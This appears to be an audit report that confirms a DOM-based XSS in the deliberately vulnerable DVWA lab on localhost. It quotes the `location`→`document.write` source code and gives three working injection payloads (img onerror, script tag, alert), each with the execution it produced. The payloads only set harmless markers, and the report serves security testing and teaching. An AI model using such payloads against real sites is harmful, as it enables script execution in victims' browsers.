# H5 Independent Audit — DOM-based XSS at `/vulnerabilities/xss_d/`

**Hypothesis:** A client-side script at `vulnerabilities/xss_d/` writes a URL parameter into the DOM without sanitization, enabling DOM-based XSS.  
**Class:** xss-dom  
**Location:** `vulnerabilities/xss_d/`  
**Auditor method:** independent-subagent (Playwright headless Chromium; no verifier evidence consulted)  
**Date:** 2026-08-02  
**Target:** http://localhost:4280 (security cookie = `low`)

## Setup (independent)

1. Playwright Chromium → `GET /login.php`, submit `admin` / `password`
2. `GET /security.php`, set security level to `low` (cookie `security=low` confirmed)
3. Authenticated session used for all subsequent navigations to `/vulnerabilities/xss_d/`

## Success criteria (auditor-defined)

Finding is real only if:

1. Client-side code reads a URL query value and inserts it into the live DOM without adequate encoding, **and**
2. An auditor-chosen payload causes attacker-controlled JavaScript to run in the page context (observable side effect: global property set and/or `alert` dialog).

Marker chosen by auditor (not reused from any prior test): `AUDIT_H5_DOM_772491`.

## Source observation (read-only clone, independent)

In `targets/dvwa/vulnerabilities/xss_d/index.php` (low security includes empty `source/low.php` with no protections), the page embeds:

```javascript
if (document.location.href.indexOf("default=") >= 0) {
  var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
  document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
  document.write("<option value='' disabled='disabled'>----</option>");
}
```

`lang` is taken from `location.href` after `default=` and passed into `document.write` / `decodeURI` with no sanitization. That is a classic DOM XSS source→sink pattern (`location` → `document.write`).

## Tests executed

### 1. Baseline — safe `default=English`

```
GET /vulnerabilities/xss_d/?default=English
Cookie: PHPSESSID=…; security=low
```

**Observed:** Language `<select>` renders normal options; `window.__AUDIT_H5` is `null` (no prior execution).

### 2. Attribute/text breakout + `img` onerror (primary)

Payload (auditor-designed):

```
default='><img src=x onerror="window.__AUDIT_H5='AUDIT_H5_DOM_772491'">
```

Navigation via `window.location.href = …` (and equivalently CDP `Page.navigate`) so the browser delivers the crafted query to the page scripts.

**Observed:**

- `window.__AUDIT_H5 === "AUDIT_H5_DOM_772491"` (attacker JS ran)
- `img[src=x]` present in the rendered DOM (count = 1)
- Console: failed load of `x` (expected for the onerror trigger)
- Final URL (browser-normalized):  
  `…/vulnerabilities/xss_d/?default=%27%3E%3Cimg%20src=x%20onerror=%22window.__AUDIT_H5=%27AUDIT_H5_DOM_772491%27%22%3E`

**Rendered sink excerpt (`.vulnerable_code_area`):**

```html
<option value="%27%3E%3Cimg%20src=x%20onerror=%22window.__AUDIT_H5=%27AUDIT_H5_DOM_772491%27%22%3E">
  '&gt;<img src="x" onerror="window.__AUDIT_H5='AUDIT_H5_DOM_772491'">
</option>
```

`decodeURI(lang)` rehydrates HTML special characters into the `document.write` stream, so the browser parses a real `<img onerror=…>` node and executes the handler.

### 3. Script-tag payload

```
default='><script>window.__AUDIT_H5_B='AUDIT_H5_DOM_772491_B'</script>
```

**Observed:** `window.__AUDIT_H5_B === "AUDIT_H5_DOM_772491_B"`.

### 4. Dialog proof (`alert`)

```
default='><script>alert('AUDIT_H5_DOM_772491')</script>
```

**Observed:** Playwright dialog event:

```json
{"type":"alert","message":"AUDIT_H5_DOM_772491"}
```

## Verdict

**audited-confirmed**

Independent browser reproduction shows that `default=` is read from the URL on the client and written into the DOM via `document.write`/`decodeURI` without sanitization. Auditor marker `AUDIT_H5_DOM_772491` executed as JavaScript (global assignment and `alert`) under security level `low`. Hypothesis statement holds.
